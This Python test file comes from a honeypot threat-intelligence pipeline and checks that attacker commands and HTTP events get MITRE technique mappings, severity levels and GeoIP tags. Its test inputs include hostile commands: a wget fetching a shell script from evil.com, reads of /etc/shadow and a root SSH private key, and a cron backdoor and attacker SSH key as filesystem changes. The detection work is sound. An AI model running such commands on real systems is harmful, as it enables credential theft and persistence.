"""
CI/CDecoy — Pipeline Enrichment Integration Tests

Tests that verify the CTI pipeline's enrichment logic produces correct
results using the REAL enrich_event() and classify_command() functions.
No mocking of enrichment internals — command classification, MITRE mapping,
severity assignment, and GeoIP private-IP detection all run for real.

The GeoIP reader is mocked only when testing public-IP geo lookups
(the MaxMind database file is not available in CI).
"""

from unittest.mock import MagicMock

import enrichment as enr
from enrichment import classify_fs_delta, enrich_event

# ══════════════════════════════════════════════════════
#  1. Command event gets MITRE techniques
# ══════════════════════════════════════════════════════


class TestCommandEventGetsMitreTechniques:
    def test_command_event_gets_mitre_techniques(self):
        """Send a command.exec event with 'whoami' and verify MITRE
        techniques are returned with correct structure."""
        result = enrich_event(
            {
                "event_type": "command.exec",
                "data": {"command": "whoami"},
            }
        )
        techniques = result["mitre_techniques"]
        assert len(techniques) >= 1
        assert any(t["technique_id"] == "T1033" for t in techniques)
        # Verify structure of returned technique dicts
        for t in techniques:
            assert "technique_id" in t
            assert "technique_name" in t
            assert "tactic" in t


# ══════════════════════════════════════════════════════
#  2. High-severity command classified correctly
# ══════════════════════════════════════════════════════


class TestHighSeverityCommandClassified:
    def test_cat_etc_shadow_is_high(self):
        """cat /etc/shadow should produce high severity."""
        result = enrich_event(
            {
                "event_type": "command.exec",
                "data": {"command": "cat /etc/shadow"},
            }
        )
        assert result["severity"] in ("high", "critical")

    def test_wget_payload_is_high(self):
        """wget of a remote script should produce high severity."""
        result = enrich_event(
            {
                "event_type": "command.exec",
                "data": {"command": "wget http://evil.com/shell.sh"},
            }
        )
        assert result["severity"] in ("high", "critical")

    def test_ssh_private_key_is_high(self):
        """Reading an SSH private key should produce high severity."""
        result = enrich_event(
            {
                "event_type": "command.exec",
                "data": {"command": "cat /root/.ssh/id_rsa"},
            }
        )
        assert result["severity"] in ("high", "critical")


# ══════════════════════════════════════════════════════
#  3. Honeytoken event gets critical severity
# ══════════════════════════════════════════════════════


class TestHoneytokenEventCriticalSeverity:
    def test_honeytoken_accessed_is_critical(self):
        """honeytoken.accessed events should get critical severity."""
        result = enrich_event(
            {
                "event_type": "honeytoken.accessed",
                "data": {
                    "token_id": "tok-abc123",
                    "token_type": "aws-key",
                    "client_ip": "198.51.100.42",
                },
            }
        )
        assert result["severity"] == "critical"
        assert len(result["mitre_techniques"]) >= 1
        assert any(t["technique_id"] == "T1552.001" for t in result["mitre_techniques"])
        assert "credential-access" in result["tags"]

    def test_honeytoken_ssh_key_includes_private_key_technique(self):
        """honeytoken.accessed with ssh-key type should include T1552.004."""
        result = enrich_event(
            {
                "event_type": "honeytoken.accessed",
                "data": {
                    "token_id": "tok-ssh1",
                    "token_type": "ssh-key",
                    "client_ip": "10.0.0.5",
                },
            }
        )
        assert result["severity"] == "critical"
        assert any(t["technique_id"] == "T1552.004" for t in result["mitre_techniques"])


# ══════════════════════════════════════════════════════
#  4. Credential reuse event gets critical severity
# ══════════════════════════════════════════════════════


class TestCredentialReuseCriticalSeverity:
    def test_credential_reuse_is_critical(self):
        """honeytoken.credential_reuse events should get critical severity."""
        result = enrich_event(
            {
                "event_type": "honeytoken.credential_reuse",
                "data": {
                    "username": "admin",
                    "credential_id": "sha256:abc123",
                    "client_ip": "198.51.100.42",
                },
            }
        )
        assert result["severity"] == "critical"
        assert len(result["mitre_techniques"]) >= 1
        assert "credential-access" in result["tags"]


# ══════════════════════════════════════════════════════
#  5. Unknown / benign command gets info or low severity
# ══════════════════════════════════════════════════════


class TestUnknownCommandInfoSeverity:
    def test_echo_hello_is_info(self):
        """A benign 'echo hello' command should get info severity."""
        result = enrich_event(
            {
                "event_type": "command.exec",
                "data": {"command": "echo hello"},
            }
        )
        assert result["severity"] in ("info", "low")

    def test_clear_is_info(self):
        """The 'clear' command should get info severity."""
        result = enrich_event(
            {
                "event_type": "command.exec",
                "data": {"command": "clear"},
            }
        )
        assert result["severity"] in ("info", "low")

    def test_benign_has_no_techniques(self):
        """Benign commands should produce no MITRE techniques."""
        result = enrich_event(
            {
                "event_type": "command.exec",
                "data": {"command": "echo hello world"},
            }
        )
        assert result["mitre_techniques"] == []


# ══════════════════════════════════════════════════════
#  6. Filesystem delta classified with source field
# ══════════════════════════════════════════════════════


class TestFsDeltaSourceField:
    def test_fs_delta_techniques_include_source(self):
        """classify_fs_delta techniques should include a 'source' field
        containing the file path that triggered the match."""
        delta = {
            "files_created": [
                {
                    "path": "/root/.ssh/authorized_keys",
                    "content_preview": "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFake attacker@evil",
                    "permissions": "0644",
                },
            ],
        }
        result = classify_fs_delta(delta)
        techniques = result["mitre_techniques"]
        assert len(techniques) >= 1
        for t in techniques:
            assert "source" in t, f"Technique {t['technique_id']} missing 'source' field"
        # The authorized_keys path should appear as the source
        assert any(t["source"] == "/root/.ssh/authorized_keys" for t in techniques)

    def test_fs_delta_cron_persistence(self):
        """A file created under /etc/cron.d should trigger persistence."""
        delta = {
            "files_created": [
                {
                    "path": "/etc/cron.d/backdoor",
                    "content_preview": "* * * * * root /tmp/.hidden/beacon",
                    "permissions": "0644",
                },
            ],
        }
        result = classify_fs_delta(delta)
        assert any(t["technique_id"] == "T1053.003" for t in result["mitre_techniques"])
        # Source should reference the cron path
        cron_techs = [t for t in result["mitre_techniques"] if t["technique_id"] == "T1053.003"]
        assert all("source" in t for t in cron_techs)


# ══════════════════════════════════════════════════════
#  7. GeoIP enrichment for public IP
# ══════════════════════════════════════════════════════


class TestGeoIPPublicIP:
    def test_geoip_enrichment_for_public_ip(self):
        """A public IP should get geo enrichment fields when a GeoIP
        reader is available (mocked here since the DB file is absent in CI)."""
        mock_response = MagicMock()
        mock_response.country.iso_code = "US"
        mock_response.country.name = "United States"
        mock_response.city.name = "Ashburn"
        mock_response.location.latitude = 39.0438
        mock_response.location.longitude = -77.4874

        mock_reader = MagicMock()
        mock_reader.city.return_value = mock_response
        mock_reader.asn.side_effect = Exception("not supported")

        original_reader = enr._geoip_reader
        original_attempted = enr._geoip_init_attempted
        try:
            enr._geoip_reader = mock_reader
            enr._geoip_init_attempted = True

            result = enrich_event(
                {
                    "event_type": "command.exec",
                    "data": {"command": "whoami", "client_ip": "8.8.8.8"},
                }
            )
            geo = result["geo"]
            assert geo["country"] == "US"
            assert geo["country_name"] == "United States"
            assert geo["city"] == "Ashburn"
            assert isinstance(geo["latitude"], int | float)
            assert isinstance(geo["longitude"], int | float)
        finally:
            enr._geoip_reader = original_reader
            enr._geoip_init_attempted = original_attempted


# ══════════════════════════════════════════════════════
#  8. GeoIP enrichment for private IP
# ══════════════════════════════════════════════════════


class TestGeoIPPrivateIP:
    def test_private_10_network(self):
        """10.x.x.x addresses should get geo={'private': True}."""
        result = enrich_event(
            {
                "event_type": "command.exec",
                "data": {"command": "whoami", "client_ip": "10.0.0.5"},
            }
        )
        assert result["geo"] == {"private": True}

    def test_private_192_168(self):
        """192.168.x.x addresses should get geo={'private': True}."""
        result = enrich_event(
            {
                "event_type": "command.exec",
                "data": {"command": "id", "client_ip": "192.168.1.100"},
            }
        )
        assert result["geo"] == {"private": True}

    def test_private_172_16(self):
        """172.16.x.x addresses should get geo={'private': True}."""
        result = enrich_event(
            {
                "event_type": "command.exec",
                "data": {"command": "hostname", "client_ip": "172.16.0.1"},
            }
        )
        assert result["geo"] == {"private": True}

    def test_loopback(self):
        """127.0.0.1 should get geo={'private': True}."""
        result = enrich_event(
            {
                "event_type": "command.exec",
                "data": {"command": "ls", "client_ip": "127.0.0.1"},
            }
        )
        assert result["geo"] == {"private": True}


# ══════════════════════════════════════════════════════
#  9. Enrichment with empty command
# ══════════════════════════════════════════════════════


class TestEnrichmentEmptyCommand:
    def test_empty_string_command(self):
        """An empty command string should not crash and should return
        valid enrichment with no techniques."""
        result = enrich_event(
            {
                "event_type": "command.exec",
                "data": {"command": ""},
            }
        )
        assert result["mitre_techniques"] == []
        assert result["tool_signatures"] == []
        assert isinstance(result["severity"], str)
        assert isinstance(result["tags"], list)
        assert isinstance(result["geo"], dict)

    def test_none_command(self):
        """A None command value should not crash."""
        result = enrich_event(
            {
                "event_type": "command.exec",
                "data": {"command": None},
            }
        )
        assert result["mitre_techniques"] == []
        assert isinstance(result["severity"], str)

    def test_whitespace_only_command(self):
        """A whitespace-only command should not crash."""
        result = enrich_event(
            {
                "event_type": "command.exec",
                "data": {"command": "   "},
            }
        )
        assert isinstance(result["mitre_techniques"], list)
        assert isinstance(result["severity"], str)


# ══════════════════════════════════════════════════════
#  10. Enrichment with missing data field
# ══════════════════════════════════════════════════════


class TestEnrichmentMissingDataField:
    def test_no_data_key(self):
        """An event with no 'data' key should not crash."""
        result = enrich_event(
            {
                "event_type": "command.exec",
            }
        )
        assert isinstance(result["mitre_techniques"], list)
        assert isinstance(result["tool_signatures"], list)
        assert isinstance(result["severity"], str)
        assert isinstance(result["tags"], list)
        assert isinstance(result["geo"], dict)

    def test_data_is_none(self):
        """An event where data is None should not crash."""
        result = enrich_event(
            {
                "event_type": "command.exec",
                "data": None,
            }
        )
        assert isinstance(result["mitre_techniques"], list)
        assert isinstance(result["severity"], str)

    def test_data_is_string(self):
        """An event where data is a string (not dict) should not crash."""
        result = enrich_event(
            {
                "event_type": "command.exec",
                "data": "some raw string data",
            }
        )
        assert isinstance(result["mitre_techniques"], list)
        assert isinstance(result["severity"], str)

    def test_completely_empty_event(self):
        """A completely empty dict should not crash enrich_event."""
        result = enrich_event({})
        assert set(result.keys()) == {
            "mitre_techniques",
            "tool_signatures",
            "severity",
            "tags",
            "geo",
        }


# ══════════════════════════════════════════════════════
#  11. HTTP event enrichment — injection tag expansion
# ══════════════════════════════════════════════════════


class TestHttpEventInjectionTagExpansion:
    """HTTP events carry a pre-classified enrichment dict from the HTTP
    decoy's classifier. The CTI pipeline should expand injection tags
    (sqli, xss, path-traversal, etc.) into individual MITRE techniques."""

    def _make_http_event(
        self,
        tags,
        technique_id=None,
        technique_name="",
        tactic="",
        severity="info",
        tool_signature=None,
        method="GET",
        path="/test",
    ):
        enrichment = {
            "technique_id": technique_id,
            "technique_name": technique_name,
            "tactic": tactic,
            "severity": severity,
            "tags": tags,
            "tool_signature": tool_signature,
        }
        return {
            "event_type": "http.request",
            "source_ip": "10.0.0.1",
            "data": {
                "method": method,
                "path": path,
                "user_agent": "test-agent",
                "enrichment": enrichment,
            },
        }

    def test_sqli_tag_maps_to_T1190(self):
        """An HTTP event with 'sqli' tag should produce T1190."""
        event = self._make_http_event(
            tags=["sqli"],
            technique_id="T1190",
            technique_name="Exploit Public-Facing Application",
            tactic="initial-access",
            severity="high",
        )
        result = enrich_event(event)
        assert any(t["technique_id"] == "T1190" for t in result["mitre_techniques"])
        assert result["severity"] in ("high", "critical")

    def test_xss_tag_maps_to_T1059_007(self):
        """An HTTP event with 'xss' tag should produce T1059.007."""
        event = self._make_http_event(
            tags=["xss"],
            severity="high",
        )
        result = enrich_event(event)
        assert any(t["technique_id"] == "T1059.007" for t in result["mitre_techniques"])

    def test_path_traversal_tag_maps_to_T1083(self):
        """An HTTP event with 'path-traversal' tag should produce T1083."""
        event = self._make_http_event(
            tags=["path-traversal"],
            severity="medium",
        )
        result = enrich_event(event)
        assert any(t["technique_id"] == "T1083" for t in result["mitre_techniques"])

    def test_multiple_injection_tags_produce_multiple_techniques(self):
        """An event with both sqli and xss should produce both T1190 and T1059.007."""
        event = self._make_http_event(
            tags=["sqli", "xss"],
            technique_id="T1190",
            technique_name="Exploit Public-Facing Application",
            tactic="initial-access",
            severity="high",
        )
        result = enrich_event(event)
        tech_ids = {t["technique_id"] for t in result["mitre_techniques"]}
        assert "T1190" in tech_ids
        assert "T1059.007" in tech_ids

    def test_injection_severity_is_high(self):
        """HTTP events with injection tags should get at least high severity."""
        for tag in ("sqli", "xss", "ssti", "template-injection"):
            event = self._make_http_event(tags=[tag], severity="info")
            result = enrich_event(event)
            assert result["severity"] in (
                "high",
                "critical",
            ), f"Tag '{tag}' should produce high or critical severity, got {result['severity']}"

    def test_recon_severity_is_low(self):
        """HTTP events with recon tags should get low severity."""
        event = self._make_http_event(tags=["recon"], severity="low")
        result = enrich_event(event)
        assert result["severity"] == "low"

    def test_log4shell_is_critical(self):
        """log4shell tag should produce critical severity."""
        event = self._make_http_event(
            tags=["log4shell"],
            technique_id="T1190",
            technique_name="Exploit Public-Facing Application",
            tactic="initial-access",
            severity="high",
        )
        result = enrich_event(event)
        assert result["severity"] == "critical"


# ══════════════════════════════════════════════════════
#  12. HTTP event enrichment — tool signature merging
# ══════════════════════════════════════════════════════


class TestHttpEventToolSignatureMerging:
    def test_classifier_tool_signature_included(self):
        """Tool signature from HTTP classifier should appear in output."""
        event = {
            "event_type": "http.request",
            "source_ip": "10.0.0.1",
            "data": {
                "method": "GET",
                "path": "/admin",
                "enrichment": {
                    "technique_id": "T1078",
                    "technique_name": "Valid Accounts",
                    "tactic": "credential-access",
                    "severity": "high",
                    "tags": ["admin-panel"],
                    "tool_signature": "Nikto",
                },
            },
        }
        result = enrich_event(event)
        assert "Nikto" in result["tool_signatures"]

    def test_extra_tool_signatures_merged(self):
        """tool_signatures in event data should be merged with classifier's."""
        event = {
            "event_type": "http.request",
            "source_ip": "10.0.0.1",
            "data": {
                "method": "GET",
                "path": "/",
                "tool_signatures": ["custom-scanner"],
                "enrichment": {
                    "technique_id": None,
                    "technique_name": None,
                    "tactic": None,
                    "severity": "info",
                    "tags": [],
                    "tool_signature": "sqlmap",
                },
            },
        }
        result = enrich_event(event)
        assert "sqlmap" in result["tool_signatures"]
        assert "custom-scanner" in result["tool_signatures"]


# ══════════════════════════════════════════════════════
#  13. HTTP event enrichment — admin panel POST → T1078
# ══════════════════════════════════════════════════════


class TestHttpAdminPanelCredentialAccess:
    def test_admin_panel_post_maps_to_T1078(self):
        """POST to admin panel should map to T1078 Valid Accounts."""
        event = {
            "event_type": "http.request",
            "source_ip": "10.0.0.1",
            "data": {
                "method": "POST",
                "path": "/admin/login",
                "enrichment": {
                    "technique_id": "T1078",
                    "technique_name": "Valid Accounts",
                    "tactic": "credential-access",
                    "severity": "high",
                    "tags": ["admin-panel"],
                    "tool_signature": None,
                },
            },
        }
        result = enrich_event(event)
        assert any(t["technique_id"] == "T1078" for t in result["mitre_techniques"])
        assert "credential-access" in result["tags"]

    def test_admin_panel_get_does_not_add_T1078_twice(self):
        """GET to admin panel should not add T1078 as credential-access
        (GET is not a credential submission)."""
        event = {
            "event_type": "http.request",
            "source_ip": "10.0.0.1",
            "data": {
                "method": "GET",
                "path": "/admin",
                "enrichment": {
                    "technique_id": "T1078",
                    "technique_name": "Valid Accounts",
                    "tactic": "credential-access",
                    "severity": "high",
                    "tags": ["admin-panel"],
                    "tool_signature": None,
                },
            },
        }
        result = enrich_event(event)
        # T1078 should still be present (from primary technique), but
        # the admin-panel POST branch should NOT have fired
        t1078_count = sum(1 for t in result["mitre_techniques"] if t["technique_id"] == "T1078")
        assert t1078_count == 1  # Only from primary, not duplicated


# ══════════════════════════════════════════════════════
#  14. HTTP enrichment output structure
# ══════════════════════════════════════════════════════


class TestHttpEnrichmentOutputStructure:
    def test_output_has_required_keys(self):
        """HTTP enrichment result should have all required keys."""
        event = {
            "event_type": "http.request",
            "source_ip": "10.0.0.1",
            "data": {
                "method": "GET",
                "path": "/robots.txt",
                "enrichment": {
                    "technique_id": "T1595",
                    "technique_name": "Active Scanning",
                    "tactic": "reconnaissance",
                    "severity": "low",
                    "tags": ["recon"],
                    "tool_signature": None,
                },
            },
        }
        result = enrich_event(event)
        assert set(result.keys()) == {
            "mitre_techniques",
            "tool_signatures",
            "severity",
            "tags",
            "geo",
        }
        assert isinstance(result["mitre_techniques"], list)
        assert isinstance(result["tool_signatures"], list)
        assert isinstance(result["severity"], str)
        assert isinstance(result["tags"], list)
        assert isinstance(result["geo"], dict)

    def test_tags_are_deduplicated(self):
        """Tags in the enrichment output should not contain duplicates."""
        event = {
            "event_type": "http.request",
            "source_ip": "10.0.0.1",
            "data": {
                "method": "GET",
                "path": "/",
                "enrichment": {
                    "technique_id": "T1190",
                    "technique_name": "Exploit Public-Facing Application",
                    "tactic": "initial-access",
                    "severity": "high",
                    "tags": ["sqli", "initial-access", "sqli"],
                    "tool_signature": None,
                },
            },
        }
        result = enrich_event(event)
        assert len(result["tags"]) == len(set(result["tags"]))
